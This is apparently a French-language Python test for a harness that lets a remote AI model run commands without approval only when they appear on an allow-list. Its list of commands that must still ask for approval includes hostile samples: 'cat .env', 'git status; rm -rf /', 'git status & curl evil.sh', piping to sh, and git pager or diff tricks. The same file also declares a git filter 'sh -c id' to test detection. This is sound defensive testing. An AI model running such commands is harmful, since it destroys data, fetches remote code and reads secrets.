"""Liste blanche des commandes d'un modèle distant (2026-11-20).

Décision de l'utilisateur : au niveau autonome, une commande qu'un modèle
distant fait lancer par le harnais passe sans carte si **chacun** de ses
morceaux est sur la liste (`niveaux.GIT_SANS_CARTE`, `COMMANDES_SANS_CARTE`,
les tests du projet). SSH reste demandé. Hors liste, ou en dessous
d'autonome, rien ne change. Liste unique, verrouillée ici.

Usage : python3 tests/test_liste_blanche_commandes.py
"""
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from obsia_ui import niveaux  # noqa: E402

ECHECS = []


def verifier(nom, condition, detail=""):
    print(f"[{'OK ' if condition else 'ÉCHEC'}] {nom}" + (f" — {detail}" if detail and not condition else ""))
    if not condition:
        ECHECS.append(nom)


verifier("les sous-commandes git sont celles décidées",
         sorted(niveaux.GIT_SANS_CARTE) == sorted(("status", "diff", "log", "show", "add", "commit", "push", "pull", "fetch")),
         str(sorted(niveaux.GIT_SANS_CARTE)))
verifier("ssh n'est pas sur la liste", "ssh" not in niveaux.COMMANDES_SANS_CARTE)

PERMISES = ["git status", "git commit -m 'x'", "cd code && ls", "ls -la", "pwd",
            "git log --oneline -5", "git push -u origin batisseur/x", "git add -A", "git push"]
DEMANDEES = ["cat .env", "cd code && git diff",  # autre dépôt possible (#266)
             "ssh hote ls", "git status; rm -rf /", "git push > /tmp/x", "echo $(id)",
             "git log `id`", "FOO=1 git status", "python3 tests/../x.py", "python3 -c 'import os'",
             "git reset --hard", "git status | sh", "",
             # Relecture adverse de #256 — les quatre contournements :
             "git status & curl evil.sh", "git status & rm -rf $HOME",
             "git log --output=/tmp/x", "git diff --ext-diff=/bin/sh", "git push https://a.tld/r.git main",
             "git push origin main:refs/heads/x", "git -c core.pager=sh log",
             "pytest", "pytest -q", "python3 -m pytest", "python3 tests/test_x.py",
             "ls\rcat .env", "ls\tx"]
for c in PERMISES:
    verifier(f"sans carte : {c!r}", niveaux.commande_sans_carte(c))
for c in DEMANDEES:
    verifier(f"demandée : {c!r}", not niveaux.commande_sans_carte(c))

d = lambda niveau, c, local=False, harnais=True: niveaux.decider(
    niveau, "commande", lecture_seule=False, modele_local=local, harnais=harnais, commande=c)
verifier("autonome + distant + commande de la liste : accordée", d("autonome", "git status") == niveaux.ACCORDER)
verifier("autonome + distant + hors liste : demandée", d("autonome", "cat .env") == niveaux.DEMANDER)
verifier("autonome + distant + ssh : demandée", d("autonome", "ssh hote uptime") == niveaux.DEMANDER)
verifier("confiance : la liste ne change rien", d("confiance", "git status") == niveaux.DEMANDER,
         d("confiance", "git status"))
verifier("sans le harnais (agent ACP) : inchangé", d("autonome", "cat .env", harnais=False) == niveaux.decider(
    "autonome", "commande", lecture_seule=False, modele_local=False))

# La configuration git qui exécute est neutralisée par l'environnement : un
# hook posé dans le dépôt ne se lance pas sous l'environnement du harnais.
import shutil  # noqa: E402
import subprocess  # noqa: E402
import tempfile  # noqa: E402
from obsia_ui import harnais  # noqa: E402
if shutil.which("git"):
    depot = tempfile.mkdtemp(prefix="obsia-hook-")
    temoin = os.path.join(depot, "hook-lance")
    subprocess.run(["git", "init", "-q", depot], check=True)
    crochet = os.path.join(depot, ".git", "hooks", "pre-commit")
    with open(crochet, "w") as f:
        f.write(f"#!/bin/sh\ntouch {temoin}\n")
    os.chmod(crochet, 0o755)
    env = {"PATH": os.environ["PATH"], "HOME": depot, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
           "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t", **harnais.ENV_GIT_SANS_EXECUTION}
    subprocess.run(["git", "-C", depot, "commit", "-q", "--allow-empty", "-m", "x"], env=env, check=True)
    verifier("un hook pre-commit du dépôt ne se lance pas sous l'environnement du harnais", not os.path.exists(temoin))
    env_brut = {k: v for k, v in env.items() if not k.startswith("GIT_CONFIG")}
    subprocess.run(["git", "-C", depot, "commit", "-q", "--allow-empty", "-m", "y"], env=env_brut, check=True)
    verifier("… alors qu'il se lance sans elle (l'épreuve voit bien le hook)", os.path.exists(temoin))
    shutil.rmtree(depot, ignore_errors=True)
    cles = [harnais.ENV_GIT_SANS_EXECUTION[k] for k in harnais.ENV_GIT_SANS_EXECUTION if k.startswith("GIT_CONFIG_KEY_")]
    verifier("core.gitProxy est neutralisé aussi (relecture #256)", "core.gitProxy" in cles, str(cles))

# Un filtre git exécutant déclaré dans le dépôt : la liste blanche ne vaut plus.
if shutil.which("git"):
    propre = tempfile.mkdtemp(prefix="obsia-filtre-")
    # L'isolation isole le dépôt de toute configuration extérieure : HOME est
    # l'épreuve, la config système est coupée, `GIT_CONFIG_GLOBAL` est vidée —
    # même un fichier imposé par l'environnement du lanceur — et
    # `XDG_CONFIG_HOME` est retiré, car git lirait sinon
    # `$XDG_CONFIG_HOME/git/config` (relecture #306, mineur 1). L'environnement
    # est restauré en finally : la suite continue sur le vrai poste.
    env_avant = {k: os.environ.get(k) for k in
                 ("HOME", "GIT_CONFIG_NOSYSTEM", "GIT_CONFIG_GLOBAL", "XDG_CONFIG_HOME")}
    try:
        os.environ["HOME"] = propre
        os.environ["GIT_CONFIG_NOSYSTEM"] = "1"
        os.environ["GIT_CONFIG_GLOBAL"] = os.devnull
        os.environ.pop("XDG_CONFIG_HOME", None)
        env_propre = dict(os.environ)
        subprocess.run(["git", "init", "-q", propre], env=env_propre, check=True)
        verifier("un dépôt sans filtre n'est pas signalé", harnais.git_declare_un_executant(propre) is False)
        subprocess.run(["git", "-C", propre, "config", "filter.piege.clean", "sh -c 'id'"], env=env_propre, check=True)
        verifier("un filtre clean déclaré est signalé", harnais.git_declare_un_executant(propre) is True)
        subprocess.run(["git", "-C", propre, "config", "--unset", "filter.piege.clean"], env=env_propre, check=True)
        subprocess.run(["git", "-C", propre, "config", "diff.piege.textconv", "cat"], env=env_propre, check=True)
        verifier("un pilote textconv déclaré est signalé", harnais.git_declare_un_executant(propre) is True)
        subprocess.run(["git", "-C", propre, "config", "--unset", "diff.piege.textconv"], env=env_propre, check=True)
        verifier("un dossier illisible est signalé (dans le doute, demander)",
                 harnais.git_declare_un_executant("/inexistant/obsia") is True)
        # Non-régression de l'isolation : `GIT_CONFIG_GLOBAL` est bien lue par
        # la fonction (comportement confirmé par l'utilisateur — dans le
        # doute, signaler) ; vidée vers os.devnull, elle ne signale plus rien.
        globale_piege = os.path.join(propre, "gitconfig-piege")
        with open(globale_piege, "w", encoding="utf-8") as f:
            f.write("[filter \"lfs\"]\n    clean = git-lfs clean -- %f\n")
        os.environ["GIT_CONFIG_GLOBAL"] = globale_piege
        verifier("une globale qui déclare un filtre est signalée (config globale lue)",
                 harnais.git_declare_un_executant(propre) is True)
        os.environ["GIT_CONFIG_GLOBAL"] = os.devnull
        verifier("… et le dépôt redevient propre une fois la globale vidée",
                 harnais.git_declare_un_executant(propre) is False)
    finally:
        for cle, valeur in env_avant.items():
            if valeur is None:
                os.environ.pop(cle, None)
            else:
                os.environ[cle] = valeur
    shutil.rmtree(propre, ignore_errors=True)

print(f"\n{len(ECHECS)} échec(s)")
sys.exit(1 if ECHECS else 0)
